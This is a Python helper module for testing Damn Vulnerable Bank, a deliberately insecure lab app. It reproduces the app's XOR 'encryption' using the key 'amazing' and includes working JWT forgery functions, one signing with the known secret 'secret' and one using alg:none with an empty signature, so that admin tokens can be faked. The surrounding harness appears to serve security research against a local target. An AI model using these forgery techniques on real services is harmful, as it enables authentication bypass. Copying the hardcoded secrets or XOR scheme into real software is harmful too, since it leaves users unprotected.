#!/usr/bin/env python3
"""
Exp 2 helpers — the Damn Vulnerable Bank wire protocol, reproduced from the real
backend source (BackendServer/middlewares/crypt.js and validateToken.js):

  * request/response bodies are {"enc_data": base64(XOR(json, key="amazing"))}
  * auth is a JWT: HS256 over {"username","is_admin"} signed with the literal
    secret "secret" (BackendServer/lib/api/User/login.js, validateToken.js).

Everything here is dependency-free (stdlib hmac/base64/json/urllib), so the harness
has no hidden moving parts. All helpers that touch the network save the exact bytes
sent and received under results/raw/ for evidence.
"""
import base64
import hashlib
import hmac
import json
import os
import time
import urllib.request

XOR_KEY = "amazing"          # BackendServer/middlewares/crypt.js  SECRET
JWT_SECRET = "secret"        # BackendServer/.../login.js  jwt.sign(..., "secret")
BASE = os.environ.get("DVB_BASE", "http://127.0.0.1:3000")


# ---- XOR "encryption" (reproduced from crypt.js) ----
def _xor(s: str) -> str:
    return "".join(chr(ord(c) ^ ord(XOR_KEY[i % len(XOR_KEY)])) for i, c in enumerate(s))


def enc(obj) -> dict:
    """dict/str -> {"enc_data": ...} exactly as the client would send."""
    s = obj if isinstance(obj, str) else json.dumps(obj)
    return {"enc_data": base64.b64encode(_xor(s).encode("latin-1")).decode()}


def dec(enc_data: str) -> str:
    raw = base64.b64decode(enc_data).decode("latin-1")
    return _xor(raw)


def dec_response(resp_json) -> dict:
    """Decrypt a server response {"enc_data":...} back to the JSON it hid."""
    txt = dec(resp_json["enc_data"])
    try:
        return json.loads(txt)
    except Exception:
        return {"_raw": txt}


# ---- JWT (manual HS256 + alg:none, so we can forge) ----
def _b64u(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def forge_jwt(payload: dict, secret: str = JWT_SECRET) -> str:
    header = {"alg": "HS256", "typ": "JWT"}
    seg = _b64u(json.dumps(header, separators=(",", ":")).encode()) + "." + \
          _b64u(json.dumps(payload, separators=(",", ":")).encode())
    sig = hmac.new(secret.encode(), seg.encode(), hashlib.sha256).digest()
    return seg + "." + _b64u(sig)


def forge_jwt_none(payload: dict) -> str:
    header = {"alg": "none", "typ": "JWT"}
    seg = _b64u(json.dumps(header, separators=(",", ":")).encode()) + "." + \
          _b64u(json.dumps(payload, separators=(",", ":")).encode())
    return seg + "."   # empty signature


# ---- HTTP with raw-evidence capture ----
def _save(evdir, name, obj):
    if not evdir:
        return
    os.makedirs(evdir, exist_ok=True)
    path = os.path.join(evdir, name)
    with open(path, "w") as f:
        f.write(obj if isinstance(obj, str) else json.dumps(obj, indent=2))


def post(path, body_obj=None, token=None, evdir=None, tag="", raw_token_header=None):
    """POST to the backend. body_obj is the PLAINTEXT dict (we encrypt it). Returns
    (http_status, decrypted_response_dict, raw_response_text)."""
    url = BASE + path
    data = json.dumps(enc(body_obj) if body_obj is not None else {"enc_data": enc("{}")["enc_data"]}).encode()
    headers = {"Content-Type": "application/json"}
    if token:
        headers["authorization"] = f"Bearer {token}"
    if raw_token_header is not None:
        headers["authorization"] = raw_token_header
    req = urllib.request.Request(url, data=data, headers=headers, method="POST")
    rec = {"ts": time.time(), "url": url, "headers": dict(headers),
           "body_plaintext": body_obj, "body_on_wire": data.decode()}
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            txt = r.read().decode()
            status = r.status
    except urllib.error.HTTPError as e:
        txt = e.read().decode()
        status = e.code
    rec["http_status"] = status
    rec["response_on_wire"] = txt
    try:
        dec_resp = dec_response(json.loads(txt))
    except Exception:
        dec_resp = {"_unparsed": txt[:300]}
    rec["response_decrypted"] = dec_resp
    if evdir:
        _save(evdir, f"{tag or path.strip('/').replace('/','_')}.json", rec)
    return status, dec_resp, txt


def get(path, evdir=None, tag=""):
    url = BASE + path
    req = urllib.request.Request(url, method="GET")
    rec = {"ts": time.time(), "url": url, "method": "GET"}
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            txt = r.read().decode()
            status = r.status
    except urllib.error.HTTPError as e:
        txt = e.read().decode()
        status = e.code
    rec["http_status"] = status
    rec["response_on_wire"] = txt
    try:
        rec["response_decrypted"] = dec_response(json.loads(txt))
    except Exception:
        rec["response_decrypted"] = {"_unparsed": txt[:300]}
    if evdir:
        _save(evdir, f"{tag or 'get'}.json", rec)
    return rec["http_status"], rec.get("response_decrypted"), txt
